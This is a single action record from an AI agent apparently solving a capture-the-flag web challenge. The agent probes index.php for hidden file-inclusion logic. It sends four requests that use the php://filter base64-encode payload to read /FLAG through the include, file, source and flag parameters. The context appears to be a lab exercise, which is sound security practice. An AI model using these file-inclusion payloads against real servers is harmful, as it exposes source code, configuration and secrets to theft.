# Action Call Record

## Action

- Name: tool_compose
- Human Readable Thought: 测试index.php上include/file/source/flag等非page参数的隐藏包含逻辑

## Params

```json
{"@action":"tool_compose","human_readable_thought":"测试index.php上include/file/source/flag等非page参数的隐藏包含逻辑","identifier":"index_page_alt_params","next_movements":[{"id":"chunked_transfer_test","op":"done"},{"content":"测试index.php上include/file/source等非page参数的隐藏包含逻辑","id":"index_alt_params","op":"add"}],"tool_compose_payload":"[{\"call_id\":\"index_include_param\",\"tool_name\":\"do_http_request\",\"call_intent\":\"/?include=php://filter/convert.base64-encode/resource=/FLAG 测试index.php的include参数是否有独立包含逻辑\",\"depends_on\":[]},{\"call_id\":\"index_file_param\",\"tool_name\":\"do_http_request\",\"call_intent\":\"/?file=php://filter/convert.base64-encode/resource=/FLAG 测试index.php的file参数\",\"depends_on\":[]},{\"call_id\":\"index_source_param\",\"tool_name\":\"do_http_request\",\"call_intent\":\"/?source=php://filter/convert.base64-encode/resource=/FLAG 测试index.php的source参数\",\"depends_on\":[]},{\"call_id\":\"index_flag_param\",\"tool_name\":\"do_http_request\",\"call_intent\":\"/?flag=php://filter/convert.base64-encode/resource=/FLAG 测试index.php的flag参数\",\"depends_on\":[]}]"}
```

